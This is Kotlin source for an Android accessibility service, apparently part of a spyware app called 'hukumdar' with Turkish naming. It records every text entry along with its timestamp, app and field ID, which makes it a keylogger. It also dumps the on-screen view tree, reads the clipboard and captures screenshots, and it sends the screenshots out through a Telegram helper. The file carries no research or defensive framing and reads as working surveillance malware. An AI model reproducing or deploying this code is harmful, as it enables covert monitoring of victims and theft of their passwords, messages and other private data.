// android/app/src/main/java/com/hukumdar/app/ErisimServisi.kt
package com.hukumdar.app

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.ClipboardManager
import android.content.Context
import android.graphics.Bitmap
import android.os.Build
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.io.File
import java.io.FileOutputStream
import java.text.SimpleDateFormat
import java.util.ArrayDeque
import java.util.Date
import java.util.Locale

class ErisimServisi : AccessibilityService() {

    companion object {
        const val CHANNEL_ERISIM = "erisim"
        const val MAX_TUS_TAMPON = 80
        const val MAX_DUGUM = 250
        const val MAX_DERINLIK = 25

        @Volatile var instance: ErisimServisi? = null
    }

    private val tusTampon = ArrayDeque<String>()
    @Volatile private var sonPaket: String = ""
    @Volatile private var sonBaslik: String = ""
    @Volatile private var sonOdakViewId: String = ""
    private val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale("tr", "TR"))

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        try {
            val info = serviceInfo
            info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK
            info.flags = info.flags or
                AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS or
                AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
            info.notificationTimeout = 100
            info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            serviceInfo = info
        } catch (_: Throwable) {}
        try {
            if (Build.VERSION.SDK_INT >= 26) {
                val nm = getSystemService(NotificationManager::class.java)
                nm.createNotificationChannel(
                    NotificationChannel(CHANNEL_ERISIM, "Erişim", NotificationManager.IMPORTANCE_MIN)
                )
            }
        } catch (_: Throwable) {}
    }

    override fun onInterrupt() {
        instance = null
    }

    override fun onDestroy() {
        instance = null
        super.onDestroy()
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        try {
            val paket = event.packageName?.toString() ?: ""
            when (event.eventType) {
                AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                    sonPaket = paket
                    val sinif = event.className?.toString() ?: ""
                    val baslik = event.text?.joinToString(" ") { it?.toString() ?: "" }?.trim() ?: ""
                    sonBaslik = if (baslik.isNotBlank()) baslik else sinif
                }
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                    val metin = event.text?.joinToString("") { it?.toString() ?: "" }?.trim() ?: ""
                    if (metin.isNotEmpty()) {
                        val viewId = try {
                            event.source?.viewIdResourceName ?: ""
                        } catch (_: Throwable) { "" }
                        val satir = "${sdf.format(Date())} | $paket | ${viewId.ifBlank { "-" }} | $metin"
                        synchronized(tusTampon) {
                            tusTampon.addLast(satir)
                            while (tusTampon.size > MAX_TUS_TAMPON) tusTampon.removeFirst()
                        }
                    }
                }
                AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                    sonOdakViewId = try {
                        event.source?.viewIdResourceName ?: ""
                    } catch (_: Throwable) { "" }
                }
            }
        } catch (_: Throwable) {}
    }

    fun anlikRapor(): String {
        val sb = StringBuilder()
        sb.appendLine("⚡ **ANLIK EKRAN DÖKÜMÜ**")
        sb.appendLine("🕒 ${sdf.format(Date())}")
        sb.appendLine()

        val kok: AccessibilityNodeInfo? = try {
            rootInActiveWindow
        } catch (_: Throwable) { null }

        val paket = kok?.packageName?.toString()?.ifBlank { sonPaket } ?: sonPaket
        sb.appendLine("📦 **Paket:** ${paket.ifBlank { "bilinmiyor" }}")
        if (sonBaslik.isNotBlank()) sb.appendLine("🪟 **Pencere:** ${sonBaslik}")
        if (sonOdakViewId.isNotBlank()) sb.appendLine("🎯 **Odak:** $sonOdakViewId")
        sb.appendLine()

        sb.appendLine("🌳 **DÜĞÜM AĞACI**")
        if (kok == null) {
            sb.appendLine("❌ Ağaç okunamadı (FLAG_SECURE veya erişim yok).")
        } else {
            var sayac = 0
            val sbDugum = StringBuilder()
            dugumDolas(kok, 0, sbDugum) { sayac++ }
            if (sayac == 0) {
                sb.appendLine("(boş — özel çizim / WebView / FLAG_SECURE)")
            } else {
                sb.append(sbDugum)
                if (sayac >= MAX_DUGUM) sb.appendLine("... (limit $MAX_DUGUM düğüm)")
            }
        }
        sb.appendLine()

        sb.appendLine("⌨️ **SON TUŞ KAYDI (${tusTampon.size})**")
        val kopya = synchronized(tusTampon) { tusTampon.toList() }
        if (kopya.isEmpty()) {
            sb.appendLine("(kayıt yok — henüz metin girişi yapılmadı veya servis yeni açıldı)")
        } else {
            kopya.takeLast(30).forEach { sb.appendLine(it) }
            if (kopya.size > 30) sb.appendLine("... (${kopya.size - 30} eski kayıt tamponda)")
        }
        sb.appendLine()

        sb.appendLine("📋 **PANO**")
        val pano = panoOku()
        if (pano.isBlank()) sb.appendLine("(boş)")
        else sb.appendLine(pano.take(1500))
        sb.appendLine()

        if (Build.VERSION.SDK_INT >= 30) {
            sb.appendLine("📸 **EKRAN GÖRÜNTÜSÜ**")
            sb.appendLine("takeScreenshot denenecek (ayrı mesajda gelir).")
        }

        return sb.toString().trimEnd()
    }

    private fun dugumDolas(node: AccessibilityNodeInfo?, derinlik: Int, sb: StringBuilder, sayac: (Int) -> Unit) {
        if (node == null || derinlik > MAX_DERINLIK) return
        val toplam = sayacCount(sb)
        if (toplam >= MAX_DUGUM) return

        try {
            val viewId = node.viewIdResourceName ?: ""
            val sinif = node.className?.toString()?.substringAfterLast('.') ?: ""
            val metin = node.text?.toString() ?: ""
            val aciklama = node.contentDescription?.toString() ?: ""
            val duzenlenebilir = node.isEditable
            val secili = node.isChecked
            val tiklanabilir = node.isClickable
            val odakli = node.isFocused

            val parcalar = mutableListOf<String>()
            if (viewId.isNotBlank()) parcalar.add("id=$viewId")
            if (sinif.isNotBlank()) parcalar.add("t=$sinif")
            if (metin.isNotBlank()) parcalar.add("text=\"${metin.replace("\n", "\\n").take(200)}\"")
            if (aciklama.isNotBlank()) parcalar.add("desc=\"${aciklama.replace("\n", "\\n").take(200)}\"")
            if (duzenlenebilir) parcalar.add("EDIT")
            if (secili) parcalar.add("CHECKED")
            if (odakli) parcalar.add("FOCUS")
            if (tiklanabilir) parcalar.add("CLICK")

            if (parcalar.isNotEmpty()) {
                val girinti = "  ".repeat(derinlik.coerceAtMost(8))
                sb.appendLine("$girinti• ${parcalar.joinToString(" | ")}")
            }
        } catch (_: Throwable) {}

        val childSayisi = try { node.childCount } catch (_: Throwable) { 0 }
        for (i in 0 until childSayisi) {
            val cocuk = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
            dugumDolas(cocuk, derinlik + 1, sb, sayac)
            try { cocuk.recycle() } catch (_: Throwable) {}
        }
    }

    private fun sayacCount(sb: StringBuilder): Int {
        return sb.count { it == '\n' }
    }

    private fun panoOku(): String {
        return try {
            val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = cm.primaryClip ?: return ""
            if (clip.itemCount == 0) return ""
            clip.getItemAt(0).coerceToText(this)?.toString()?.trim() ?: ""
        } catch (_: Throwable) { "" }
    }

    fun anlikEkranGoruntusu(ctx: Context) {
        if (Build.VERSION.SDK_INT < 30) return
        try {
            takeScreenshot(
                Display.DEFAULT_DISPLAY,
                java.util.concurrent.Executors.newSingleThreadExecutor(),
                object : TakeScreenshotCallback {
                    override fun onSuccess(screenshot: ScreenshotResult) {
                        try {
                            val hb = Bitmap.wrapHardwareBuffer(screenshot.hardwareBuffer, screenshot.colorSpace)
                            val yazilabilir = hb?.copy(Bitmap.Config.ARGB_8888, false)
                            try { screenshot.hardwareBuffer.close() } catch (_: Throwable) {}
                            if (yazilabilir != null) {
                                val dosya = File(ctx.cacheDir, "anlik_ekran.jpg")
                                FileOutputStream(dosya).use { out ->
                                    yazilabilir.compress(Bitmap.CompressFormat.JPEG, 70, out)
                                }
                                yazilabilir.recycle()
                                TelegramNet.sendPhoto(dosya, "📸 Anlık ekran")
                            }
                        } catch (_: Throwable) {}
                    }
                    override fun onFailure(errorCode: Int) {
                        try {
                            TelegramNet.sendMessage("❌ Ekran görüntüsü alınamadı (kod: $errorCode)")
                        } catch (_: Throwable) {}
                    }
                }
            )
        } catch (_: Throwable) {}
    }
}
